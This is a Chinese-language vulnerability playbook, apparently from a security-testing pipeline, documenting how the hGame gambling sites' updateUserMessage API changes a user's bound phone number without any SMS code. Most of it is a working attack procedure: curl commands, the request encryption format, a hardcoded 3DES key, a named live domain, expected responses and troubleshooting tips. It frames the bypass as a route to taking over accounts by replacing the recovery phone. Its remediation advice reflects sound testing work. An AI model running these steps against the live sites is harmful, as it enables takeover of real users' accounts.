# hGame /api/userLogin/updateUserMessage 手机号改写不校验短信验证码（OTP 整体绕过）

## 适用场景 / 这条能干什么

hGame 系多租户博彩站群（`gameTableId` 租户路由；前端 S3 静态托管、API 独立域；Login/Sign Up、VIP 体系）。
同族前端 `core.mjs` 的 `securityBindSubmit()` 里，当 `type==='phone'` 且页面不存在 `[data-phone-bind-sms-code]` 输入框时，会直接 `api.post('hgame','/userLogin/updateUserMessage',{phone:value})` —— **不带任何 smsCode**。即这是一条产品有意的第二写口，不是抓包畸形请求；同一端点还承接 password / payouts_pwd 写。

用途：持有一枚**有效会话 token** 的验证者，可在无任何短信验证码的情况下把绑定手机号改成任意值并**真实落库**。手机号是账号找回 / 二次验证因子，等价于「该因子可被无提示替换」，为后续账号接管铺路。

> 定性提示：本条**不**产生非预期资金变化，也**不是** IDOR。影响面限定为「持有效会话 + 想改自己账号的找回因子」。

## 前置条件

1. 一个**自建**账号的有效 hGame 会话 token：`POST /api/userLogin/login`（口令为注册时自设）。
2. 请求信封统一为：
   ```
   {"params":"<base64(3DES-ECB(JSON明文))>"}
   ```
   3DES-ECB / PKCS5-7 padding，key 为前端硬编码 16 字节。**KEY 必须从当次构建的前端 bundle 现取**（枚举 assets 下 JS，grep `Des`/`3DES`/`encrypt(`）。本实例 2026-11-10 构建为 `6E0CCC3CF809F78350504D4C`；换构建后抄历史值必假阴性。
3. 直连：`curl -sk --noproxy '*' --http1.1`；串行 pacing ≥4s（边缘节点偶发 TLS UNEXPECTED_EOF）。
4. 回读手段：`/open/userLogin/findUserMsg` 在本实例未挂载（返回 328172B SPA 兜底页），**只能重新登录、解密 `data` 读 `userVo.phone`** 来确认落库。

## 步骤 0：基线（记录改号前的绑定手机号）

```bash
# 登录换 token（password 必须是 32 位大写 MD5(明文口令)，字段名是 langue 不是 language）
curl -sk --noproxy '*' --http1.1 -X POST "https://<API_HOST>/api/userLogin/login" \
  -H "Content-Type: application/json" \
  --data '{"params":"<base64(3DES-ECB({\"gameTableId\":250,\"domainUrl\":\"<域>\",\"langue\":\"en_US\",\"username\":\"<login_name>\",\"password\":\"<MD5(口令)>\"}))>"
}'
```
期望：
```
HTTP 200
{"verify":{"sign":"success","desc":"Login successful"},"data":"<3DES密文>"}
```
解密 `data` → `{"token":"<uuid>","userVo":{"id":<uid>,"login_name":"<login_name>","phone":"+12025550147"}}`
记下 `userVo.id` 与 `userVo.phone` 作为基线。

## 步骤 1：改号（核心，**不带任何验证码要素**）

请求体解密后的明文，逐字段核对只有上下文 + phone：
```json
{"gameTableId":250,"domainUrl":"<域>","langue":"en_US","phone":"+12025550188"}
```
—— 无 `smsCode`、无 `deviceId`、无 `captcha`、无 `oldPhone`。

```bash
curl -sk --noproxy '*' --http1.1 -D - -X POST "https://<API_HOST>/api/userLogin/updateUserMessage" \
  -H "Content-Type: application/json" \
  -H "Authorization: <token>" \
  --data '{"params":"<base64(3DES-ECB({\"gameTableId\":250,\"domainUrl\":\"<域>\",\"langue\":\"en_US\",\"phone\":\"+12025550188\"}))>"
}'
```
期望：
```
HTTP 200 / 71B
{"verify":{"sign":"success","desc":"Operation successful"},"data":null}
```

## 步骤 2：回读确认落库（不是空操作桩）

重新执行步骤 0 的登录，解密 `data`：
```
userVo.phone = "+12025550188"      # 原为 +12025550147
```
**判据：`verify.sign=success` 且重登回读的 `userVo.phone` 确实变化** —— 两者缺一不算成立（只有 success 可能只是无副作用的成功桩）。

## 步骤 3：重复性 / 无冷却 / 无次数限制

连续再改写：`phone="+12025550188"` → `phone="+12025550199"`，每次后重登回读。
实测两发均 200 `{"sign":"success"}`，回读 `+12025550188` → `+12025550199`。无冷却、无次数限制、无验证码。

## 步骤 4：对照实验——同族正规绑定接口是**要** OTP 的

```bash
curl -sk --noproxy '*' --http1.1 -X POST "https://<API_HOST>/api/userLogin/bindPhoneBySmsOtp" \
  -H "Content-Type: application/json" -H "Authorization: <token>" \
  --data '{"params":"<base64(3DES-ECB({\"gameTableId\":250,\"domainUrl\":\"<域>\",\"langue\":\"en_US\",\"localPhone\":\"2025550123\",\"deviceId\":\"web-otp-probe-<rand>\"}))>"
}'
# 故意省略 smsCode
```
期望：
```
HTTP 200 / 95B
{"verify":{"sign":"SMS_CODE_REQUIRED","desc":"..."}}
```
**这一步是判定的关键反证**：`bindPhoneBySmsOtp` 的 DTO 里 `smsCode` 必填并进入参数层；`updateUserMessage` 同类写却不要求 —— 两条路径安全强度不一致，OTP 可被整体绕过，而非「全站没有验证码概念」。

## 步骤 5：鉴权 / 访问控制边界（别夸大）

```bash
# ① 不带 Authorization
→ HTTP 200 {"verify":{"sign":"sessionTimeOut","desc":"No access permission, please log in first"}}

# ② 带本人 token，但 body 夹带 userId=4793898 / user_id=4793898 / id=4793898
→ HTTP 200 {"sign":"success"}，但重登回读变更的是会话本人（4794713），4793898 未被触碰
```
结论：有会话鉴权门；**无 IDOR / 无跨账号改写**，服务端按会话取用户。夹带 userId 属无效尝试，别当成第二漏洞。

补充：号码格式不设防——`localPhone="123"`（非 10 位）在 `bindPhoneBySmsOtp` 回 `SMS_PHONE_ALREADY_BOUND`；前端 `/^\d{10}$/` 只是客户端校验。

## 步骤 6：资金侧差分（如实记录影响上界）

改号前后各打一次只读账务接口，逐字节比对：
- `POST /api/open/userAccount/findByUserId` → `balance=0.00 / bet_balance=70.00 / userVipCanDrawBalance=0.00`
- `POST <apinet>/apinet/api/balanceLedger/getMyDetail` → `totalBalance=70.00 / withdrawableBalance=0.00 / breakdown.wagering=70.00`
- `POST <apinet>/apinet/api/balanceLedger/getMyTransactions` → `total=2`

实测三次改写前后全部不变 → 改号不影响账务，本轮未取得任何资金收益。

## 判据汇总

| 检查 | 阳性信号 | 说明 |
|---|---|---|
| 改号响应 | 200 + `{"verify":{"sign":"success","desc":"Operation successful"},"data":null}`（71B） | 必需但不充分 |
| 落库回读 | 重登后 `userVo.phone` 变为新值 | 核心判据 |
| 可重复 | 连续 2~3 次改写均成功且落库 | 无冷却/无配额 |
| 对照 OTP 接口 | `bindPhoneBySmsOtp` 缺 smsCode → `SMS_CODE_REQUIRED` | 反证「该路径缺校验」而非「全站无校验」 |
| 鉴权门 | 无 token → `sessionTimeOut` | 影响面限定为持会话者 |
| 跨账号 | 夹带 userId 无效，只改自己 | 无 IDOR，勿夸大 |

## 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 502 / TLS UNEXPECTED_EOF / HTML 大 body | 走了本地或平台 mitm 代理。必须 `--noproxy '*'`，`-k --http1.1`，串行 ≥4s |
| `verify` 报错 / 参数解析失败 / 登录失败 | 抄了历史 3DES KEY。换构建后必须从当次 bundle 现取；password 必须是 32 位大写 MD5 |
| `sessionTimeOut` | `Authorization` 头没带 / token 已过期。重新登录换 token（该站登录无验证码，可自助续期） |
| 改完回读没变 | 打了 `/open/userLogin/findUserMsg`（未挂载，返回 SPA 兜底）。必须重登 login 读 `userVo.phone` |
| 想改别人手机号失败 | 服务端按会话取用户，无 IDOR。换 userId/user_id/id 均无效 |
| 号码被拒 | 前端 `/^\d{10}$/` 只是客户端校验；服务端对 `localPhone="123"` 也不做格式拦截，此路不通说明参数名写错（是 `phone`，不是 `localPhone`/`mobile`） |

## 影响口径（如实，未夸大）

- 风险面是「手机号这一账号找回 / 二次验证因子可被无验证码替换」。
- 前提：验证者已持有有效会话（token 泄露 / 输出编码问题 / 共享设备）。届时可把找回手机改成自己的号，进而接管账号。
- **不改账务、不产生资金收益**，不构成 IDOR。
- 修复建议：在 `updateUserMessage` 的 phone 分支复用 `bindPhoneBySmsOtp` 的 smsCode 校验（旧号 + 新号双向验证更佳），并移除前端「无 sms-code 输入框就直调」的分支逻辑。

## 证据与落盘

- task#193 / finding_id=1587（`finding_checks.verdict=verified`，`findings.status=confirmed`）。
- 2026-11-10 20:33~20:36 UTC，Linux 执行机 python3（3DES-ECB 客户端 `lib.py`，body 统一 `{"params": base64(3DES-ECB(json))}`）+ 直连 `luckyusa.link`，串行 pacing 4~6s。
- 59 发原始报文逐条落盘 `calls.jsonl`（note / URL / 密文请求 / 原始响应）与 s1~s11 脚本可复核。
- 全部请求由本机直连产生（未走平台采集代理），故无 traffic_id 可引用。